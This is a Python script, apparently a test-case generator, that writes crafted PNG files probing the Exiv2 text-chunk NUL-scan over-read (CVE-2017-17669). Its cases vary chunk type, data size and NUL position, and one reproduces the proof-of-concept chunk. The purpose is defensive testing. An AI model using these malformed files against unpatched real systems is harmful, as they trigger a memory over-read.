#!/usr/bin/env python3
"""Generate crafted PNG files that probe the keyTXTChunk NUL-scan invariant.

Usage: python3 pngkey_make_cases.py OUTDIR

Writes one PNG per case into OUTDIR and a manifest OUTDIR/cases.tsv with
columns: case, chunk_type, data_hex, note. Each PNG is
  signature + IHDR + <one text chunk> + IEND
so that Exiv2::PngImage::readMetadata reaches
Exiv2::Internal::PngChunk::decodeTXTChunk -> keyTXTChunk(cdataBuf) with
stripHeader=false (offset 0) on the text chunk's data. The CVE-2017-17669
over-read is the scan of key[keysize] for a NUL running off the end of the
cdataBuf when the chunk data holds no NUL byte in [0, size-1].

These probe the invariant rather than the PoC: the three chunk types that
reach keyTXTChunk, neighbouring data sizes, and the boundary positions of
the terminating NUL (absent, at index 0, in the middle, at the last byte).
The PoC issue_187 is a second tEXt chunk of 25 data bytes with no NUL
("Software\\x80Adobe ImageReady"); case poc25_tEXt reproduces that length.
"""
import os
import struct
import sys
import zlib

SIG = bytes([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A])


def chunk(ctype, data):
    body = ctype + data
    return struct.pack(">I", len(data)) + body + struct.pack(">I", zlib.crc32(body) & 0xffffffff)


def ihdr():
    # 32x32, 8-bit, colour type 3 (palette), as in the PoC's IHDR-shaped bytes.
    data = struct.pack(">IIBBBBB", 32, 32, 8, 3, 0, 0, 0)
    return chunk(b"IHDR", data)


def png(text_chunk):
    return SIG + ihdr() + text_chunk + chunk(b"IEND", b"")


def main():
    outdir = sys.argv[1]
    os.makedirs(outdir, exist_ok=True)
    cases = []

    def add(name, ctype, data, note):
        with open(os.path.join(outdir, name), "wb") as f:
            f.write(png(chunk(ctype.encode(), data)))
        cases.append((name, ctype, data.hex(), note))

    types = ["tEXt", "zTXt", "iTXt"]
    # 1. guard: empty text chunk (data size 0) -> pre-check throws Error 14, no read.
    for t in types:
        add("guard_%s" % t, t, b"", "empty chunk, size<=0 pre-check")
    # 2. nonul: data has no NUL byte, several sizes -> base over-reads 1 byte.
    for t in types:
        for sz in [1, 5, 25, 40]:
            add("nonul%d_%s" % (sz, t), t, bytes([0x41 + (i % 26) for i in range(sz)]),
                "no NUL in %d data bytes" % sz)
    # 3. poc25: the PoC's 25-byte no-NUL tEXt data (Software\x80Adobe ImageReady).
    add("poc25_tEXt", "tEXt", b"Software\x80Adobe ImageReady", "PoC chunk shape, 25 bytes no NUL")
    # 4. nul_start: NUL at index 0 (empty key) -> stops at keysize 0.
    for t in types:
        add("nulstart_%s" % t, t, b"\x00abcdef", "NUL at index 0, empty key")
    # 5. nul_mid: NUL in the middle (valid key) -> stops cleanly.
    for t in types:
        add("nulmid_%s" % t, t, b"Key\x00Hello world value", "NUL in middle, valid key")
    # 6. nul_end: NUL as the last data byte (keysize == size-1 boundary).
    for t in types:
        add("nulend_%s" % t, t, b"KeyAtEnd\x00", "NUL at last byte, boundary keysize=size-1")
    # 7. nul_at_second_last: NUL at size-2 (one trailing byte after key).
    for t in types:
        add("nulsec_%s" % t, t, b"KeyBeforeLast\x00X", "NUL at size-2")

    with open(os.path.join(outdir, "cases.tsv"), "w") as f:
        f.write("case\tchunk_type\tdata_hex\tnote\n")
        for row in cases:
            f.write("\t".join(row) + "\n")
    print("wrote %d cases to %s" % (len(cases), outdir))


if __name__ == "__main__":
    main()
